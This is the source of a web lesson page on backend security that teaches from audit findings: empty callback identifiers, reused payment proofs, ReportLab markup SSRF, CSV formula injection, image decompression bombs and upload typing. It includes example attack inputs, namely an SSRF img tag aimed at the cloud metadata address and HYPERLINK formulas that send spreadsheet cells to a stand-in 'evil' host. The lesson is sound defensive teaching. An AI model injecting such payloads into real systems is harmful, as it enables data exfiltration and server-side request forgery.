import type { Metadata } from 'next';

import { CodeBlock } from '@/components/features/learn/code-block';
import { CompareTable } from '@/components/features/learn/compare-table';
import { ConceptBlock } from '@/components/features/learn/concept-block';
import { KeyTakeaways } from '@/components/features/learn/key-takeaways';
import { LessonHeader } from '@/components/features/learn/lesson-header';
import { PracticeLab } from '@/components/features/learn/practice-lab';
import { Quiz } from '@/components/features/learn/quiz';
import { LessonPager } from '@/components/layout/lesson-pager';

export const metadata: Metadata = {
  title: 'Backend Thinking 06 — Webhooks, Files & Untrusted Input',
  description:
    'A bare GET that cancels a stranger’s payment, a gateway proof reused across transactions, ReportLab markup as SSRF, a 47 KB PNG that eats 730 MiB, and CSV formula injection.',
};

export default function UntrustedEdgesPage() {
  return (
    <article>
      <LessonHeader
        section="Backend Thinking · 06"
        title="Webhooks, Files & Untrusted Input"
        intro="Lesson 01 said the edges bleed. This lesson walks the edges where data enters from someone you don't control: a payment gateway's callbacks, files users upload, and user strings that end up inside another format — a PDF, an image decoder, a spreadsheet. The common thread: input is untrusted until it is bound, bounded, and escaped for the place it is going."
      />

      <ConceptBlock title="Public callbacks: empty input is input">
        <p>
          The gateway&apos;s cancel callback had to be public (<code>AllowAny</code>, no token) so
          the gateway could redirect users to it. It accepted GET and POST, read{' '}
          <code>tran_id</code> from the POST body, and did roughly:
        </p>
        <CodeBlock
          code={`tran_id = request.POST.get("tran_id", "")          # GET request → ""
txn = (PaymentTransaction.objects
       .filter(gateway_tran_id=tran_id)                   # matches every manual receipt (tran_id "")
       .exclude(status="COMPLETED")
       .latest("created_at"))
txn.status = "CANCELLED"
txn.save()`}
          language="python"
          className="mt-3"
        />
        <p>
          Manual bank-receipt payments never had a gateway <code>tran_id</code>, so they all stored{' '}
          <code>&quot;&quot;</code>. One anonymous GET with no parameters cancelled{' '}
          <strong>the newest investor&apos;s pending receipt</strong>, and staff verification then
          failed. An attacker polling it could cancel every upload as it arrived.
        </p>
        <ul className="list-disc space-y-1.5 pl-5">
          <li>
            <strong>Reject empty identifiers explicitly.</strong>{' '}
            <code>filter(x=&quot;&quot;)</code> and <code>filter(x=None)</code> are real queries
            that match real rows.
          </li>
          <li>
            <strong>Scope the lookup to what the callback is allowed to touch:</strong>{' '}
            <code>payment_method=GATEWAY, status__in=[INITIATED, PROCESSING]</code>.
          </li>
          <li>
            <strong>Accept only the methods the provider uses.</strong> <code>get = post</code> is
            an invitation.
          </li>
          <li>
            <strong>Rate-limit public callbacks</strong> — they are anonymous endpoints like any
            other.
          </li>
        </ul>
      </ConceptBlock>

      <ConceptBlock title="Bind the gateway's proof to your transaction">
        <p>
          The success callback took <code>tran_id</code> and <code>val_id</code> from the request,
          loaded the transaction by <code>tran_id</code>, asked the gateway&apos;s validation API
          about <code>val_id</code>, and accepted <code>VALID</code> if the amount matched. It never
          checked that the validation answer was <em>about this tran_id</em>, and never stopped a{' '}
          <code>val_id</code> being used twice. Result: one real 5,000 payment completed a second
          5,000 transaction — 10,000 credited.
        </p>
        <CodeBlock
          code={`v = gateway.validate(val_id)                       # server-to-server call
if v["status"] not in {"VALID", "VALIDATED"}:
    raise PaymentRejected("not valid")
if v["tran_id"] != txn.gateway_tran_id:              # proof is about THIS transaction
    raise PaymentRejected("tran_id mismatch")
if v["currency"] != txn.currency:
    raise PaymentRejected("currency mismatch")
amount = Decimal(v["amount"])                      # amount from the provider, not the request
if amount != txn.amount:
    raise PaymentRejected("amount mismatch")
txn.gateway_val_id = val_id                          # UNIQUE constraint: a proof completes once
txn.status = "COMPLETED"
txn.save()`}
          language="python"
          className="mt-3"
        />
        <p>
          The pattern for any third-party proof (payment ids, OAuth codes, signed webhook payloads,
          receipt tokens): verify it <strong>server-to-server</strong>, check every field that ties
          it to <em>your</em> object, take values from the verified answer rather than the request,
          and make it <strong>single-use with a unique constraint</strong>. Also: a production guard
          that refuses sandbox mode — the audit found sandbox was the committed production default,
          where a test card could &quot;pay&quot; a real application.
        </p>
      </ConceptBlock>

      <ConceptBlock title="Injection isn't only HTML and SQL">
        <p>
          The contract PDF was built with ReportLab, putting the investor&apos;s name, address,
          profession and nominee fields into <code>Paragraph</code> markup with f-strings.{' '}
          <code>Paragraph</code> parses a mini-XML language — including{' '}
          <code>&lt;img src=&quot;...&quot;&gt;</code>. An investor who set their profession to{' '}
          <code>&lt;img src=&quot;http://169.254.169.254/...&quot;/&gt;</code> made the{' '}
          <strong>server fetch a URL of their choosing</strong> (SSRF), and{' '}
          <code>&lt;img src=&quot;/etc/...png&quot;/&gt;</code> embedded server-local files.
        </p>
        <CodeBlock
          code={`from xml.sax.saxutils import escape as _e

# ❌
Paragraph(f"Name: <b>{user.full_name}</b>, Profession: {user.profession}", style)
# ✅
Paragraph(f"Name: <b>{_e(user.full_name)}</b>, Profession: {_e(user.profession)}", style)`}
          language="python"
          className="mt-3"
        />
        <p>
          Every time user text crosses into another language, ask &quot;what is the escaping rule of
          the <em>destination</em>?&quot; HTML templates autoescape; ReportLab markup, Markdown,
          LaTeX, shell commands, LDAP filters, email headers, regex, and CSV do not.
        </p>
      </ConceptBlock>

      <ConceptBlock title="CSV: the spreadsheet is the interpreter">
        <p>
          Bank-payout and investor-record CSV exports wrote investor-controlled strings verbatim. A
          name like <code>=HYPERLINK(&quot;http://evil/?&quot;&amp;A1,&quot;click&quot;)</code>{' '}
          becomes a live formula when staff open the file in Excel or Sheets. Neutralise cells that
          start with formula characters:
        </p>
        <CodeBlock
          code={`FORMULA_PREFIXES = ("=", "+", "-", "@", "\\t", "\\r")

def csv_safe(value) -> str:
    s = "" if value is None else str(value)
    return "'" + s if s.startswith(FORMULA_PREFIXES) else s`}
          language="python"
          className="mt-3"
        />
        <p>
          (If the CSV is uploaded to a bank system rather than opened by a person, check what that
          system accepts — a leading quote may be rejected. The fix depends on who reads the file.)
        </p>
      </ConceptBlock>

      <ConceptBlock title="Bound what you decode, not what you receive">
        <p>
          The ID-card scanner limited uploads to 10 MB. But PNG is compressed: a{' '}
          <strong>47 KB</strong> PNG of a huge blank image decoded to about <strong>731 MiB</strong>{' '}
          of pixel memory in one worker — on an instance with 1 GB for two workers. The 10 MB gate
          admitted images roughly 4.7 times larger. Any signed-up user could kill a worker shared
          with everyone else&apos;s in-flight requests.
        </p>
        <CodeBlock
          code={`from PIL import Image

MAX_PIXELS = 50_000_000          # generous: real phone photos are ~12–50 MP

def validate_image(f):
    with Image.open(f) as im:    # reads the header only, no full decode
        w, h = im.size
    if w * h > MAX_PIXELS:
        raise ValidationError("Image dimensions too large")
    f.seek(0)

# then decode at reduced resolution for analysis:
# cv2.imdecode(buf, cv2.IMREAD_REDUCED_COLOR_4) and resize to ~2400px long side`}
          language="python"
          className="mt-3"
        />
        <p>
          Same family: zip bombs, deeply nested JSON, XML entity expansion, huge pagination{' '}
          <code>limit</code> params. The size on the wire says nothing about the cost of processing.
          Bound the <em>expanded</em> size before the expensive work.
        </p>
      </ConceptBlock>

      <ConceptBlock title="Uploads: the server decides what a file is">
        <p>
          Profile photo upload stored any file with the client&apos;s extension and{' '}
          <code>Content-Type</code> — <code>profile_photo.html</code> as <code>text/html</code>. If
          that is ever served from an origin that holds credentials (a local <code>/media/</code>{' '}
          fallback when the bucket setting is missing), it is stored XSS. Validate content by
          decoding (Pillow), store with a server-chosen name and extension, set{' '}
          <code>Content-Type</code> yourself, and serve user files from a separate domain with{' '}
          <code>Content-Disposition: attachment</code> where possible. The audit praised the project
          for server-built storage keys and private buckets with short signed URLs — keep that, and
          close the fallback path.
        </p>
      </ConceptBlock>

      <CompareTable
        caption="Untrusted input → what to do before using it"
        columns={['Input', 'Bind / bound / escape', 'Audit failure']}
        rows={[
          [
            'Callback identifier',
            'Reject empty; scope lookup by method + status',
            'Empty tran_id cancelled a stranger’s receipt',
          ],
          [
            'Third-party proof',
            'Verify server-side; match every binding field; single-use unique constraint',
            'One val_id completed two transactions',
          ],
          [
            'Strings into PDF markup',
            'Escape for the destination grammar',
            'Server fetched attacker URLs; embedded local files',
          ],
          [
            'Image upload',
            'Cap decoded pixels; decode reduced',
            '47 KB → 731 MiB in a shared worker',
          ],
          [
            'Strings into CSV',
            'Neutralise formula prefixes',
            '=1+1 reached exported files verbatim',
          ],
          [
            'File type',
            'Server decides type, name, extension, Content-Type',
            'text/html stored as profile photo',
          ],
        ]}
      />

      <PracticeLab
        title="Practice: attack your own edges"
        exercises={[
          {
            prompt:
              'For every AllowAny / authentication_classes=[] view in a project, write down: which methods it accepts, what identifier it trusts, and what the query does when that identifier is empty.',
            hint: 'rg -n "AllowAny|authentication_classes = \\[\\]" -g "*.py"',
            solution:
              'rg -n "AllowAny|authentication_classes\\s*=\\s*\\[\\]|csrf_exempt" -g "*.py"\n\n# For each hit, fill the table:\n# | View | Methods | Trusted id | Query with id="" | Rate limit? |\n# | GatewayCancel | GET, POST | tran_id | filter(tran_id="") → manual receipts! | none |\n# | EmailWebhook | POST | ?secret= | n/a (secret in query string → logs) | none |\n\n# then a test per row:\ndef test_cancel_with_empty_tran_id_touches_nothing(client, pending_manual_receipt):\n    r = client.get("/api/payments/gateway/cancel/")\n    assert r.status_code == 400\n    pending_manual_receipt.refresh_from_db()\n    assert pending_manual_receipt.status == "PENDING"',
            explanation:
              'The empty-value question is the one people never ask. Also note webhook secrets in query strings: they land in access logs; prefer a header or an HMAC signature.',
            language: 'bash',
          },
          {
            prompt:
              'Write a decompression-bomb test for an image upload endpoint: generate a tiny PNG with huge dimensions in-memory and assert the API rejects it without decoding.',
            hint: 'Image.new("L", (20000, 20000)) compresses to a few hundred KB. Save to BytesIO as PNG.',
            solution:
              'import io\nfrom PIL import Image\n\ndef test_rejects_pixel_bomb(api, user):\n    buf = io.BytesIO()\n    Image.new("L", (20_000, 20_000)).save(buf, format="PNG", optimize=True)\n    assert buf.tell() < 2_000_000           # small on the wire\n    buf.seek(0); buf.name = "bomb.png"\n    api.force_authenticate(user)\n    r = api.post("/api/scan/", {"image": buf}, format="multipart")\n    assert r.status_code == 400',
            explanation:
              '400 million pixels in well under 2 MB. If this test is slow or OOMs your test runner, you just reproduced the bug.',
            language: 'python',
          },
        ]}
      />

      <KeyTakeaways
        points={[
          'Public callbacks are anonymous endpoints: reject empty identifiers, scope lookups to what the callback may touch, accept only the provider’s methods, and rate-limit.',
          'Bind third-party proofs to your object: verify server-to-server, match the transaction id and currency, take the amount from the provider, and enforce single use with a unique constraint.',
          'Escape for the destination grammar — PDF markup, CSV, Markdown, shell — not only HTML and SQL.',
          'Bound decoded size (pixels, entries, depth), not bytes on the wire.',
          'The server decides a file’s type, name, extension and Content-Type; serve user files from an origin without credentials.',
          'Guard production against sandbox/test settings with a startup check or a settings test.',
        ]}
      />

      <Quiz
        questions={[
          {
            question:
              'A webhook handler does Order.objects.filter(external_id=request.data.get("id", "")).update(status="FAILED"). What is the most dangerous input?',
            options: [
              'A very long id string',
              'No id at all — "" matches every order that never had an external id, failing them all',
              'A SQL injection payload',
            ],
            answer: 1,
            explanation:
              'The ORM parameterises SQL safely; the bug is semantic. Empty matches real rows. Reject it before querying.',
          },
          {
            question:
              'A payment success callback validates val_id with the gateway and checks the amount equals the order total. What else is required?',
            options: [
              'Nothing — amount match is sufficient',
              'Check the validation’s tran_id matches this order, and ensure each val_id can complete only one order (unique constraint)',
              'Log the val_id for auditing',
            ],
            answer: 1,
            explanation:
              'Without binding and single-use, one real payment can complete any other order of the same amount.',
          },
          {
            question:
              'User display names are inserted into a ReportLab Paragraph. Django templates already autoescape names on the website. Is the PDF safe?',
            options: [
              'Yes, the name was escaped on save',
              'No — Django escapes at render time for HTML only; ReportLab parses its own markup, including <img src>, so names must be escaped for ReportLab',
              'Yes, PDFs cannot execute code',
            ],
            answer: 1,
            explanation:
              'Escaping is per destination. Stored data is raw; each output context applies its own escaping.',
          },
          {
            question: 'Your image endpoint allows uploads up to 5 MB. Is memory use bounded?',
            options: [
              'Yes, 5 MB in, at most a few times that in memory',
              'No — compressed formats can expand by orders of magnitude; cap width × height from the header before decoding',
              'Yes, Pillow streams decoding',
            ],
            answer: 1,
            explanation:
              'A highly compressible 47 KB PNG decoded to ~731 MiB in the audit. Byte limits don’t bound pixels.',
          },
          {
            question:
              'Staff export a CSV of customer names and open it in Excel. A customer named themselves =HYPERLINK("https://evil.example/?d="&B2,"Click"). What is the risk and fix?',
            options: [
              'No risk; CSV is plain text',
              'The cell becomes a live formula that can exfiltrate neighbouring cells when clicked; prefix cells beginning with = + - @ tab or CR with a single quote',
              'Encode the file as UTF-16',
            ],
            answer: 1,
            explanation:
              'The spreadsheet is the interpreter. Neutralise formula prefixes for files humans open.',
          },
        ]}
      />

      <LessonPager />
    </article>
  );
}
